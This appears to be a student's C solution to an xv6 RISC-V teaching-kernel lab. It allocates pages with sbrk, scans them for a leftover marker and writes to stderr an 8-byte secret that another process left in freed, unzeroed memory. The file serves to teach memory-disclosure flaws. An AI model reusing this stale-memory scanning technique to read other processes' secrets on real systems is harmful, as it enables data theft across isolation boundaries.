#include "kernel/types.h"
#include "kernel/fcntl.h"
#include "user/user.h"
#include "kernel/riscv.h"

int attack_func() {
  printf("in attack ptr size : %ld\n", sizeof(char*));
  return 0;
}

int
main(int argc, char *argv[])
{
  // your code here.  you should write the secret to fd 2 using write
  // (e.g., write(2, secret, 8)

  // attack_func();
  char* end = sbrk(PGSIZE * 23);
  for (int i = 0; i < 23; i++) {
    char c[3] = {*(end+8), *(end + 9), '\0'};
    // printf("curr page : %ld , c : %s\n", ((uint64)end / PGSIZE), c);
    if (strcmp(c, "ve") == 0) {
      char* p_secret = end + 32;
      write(2, (void*)p_secret, 8);
      break; 
    }
    end += PGSIZE;
  }

  exit(1);
}
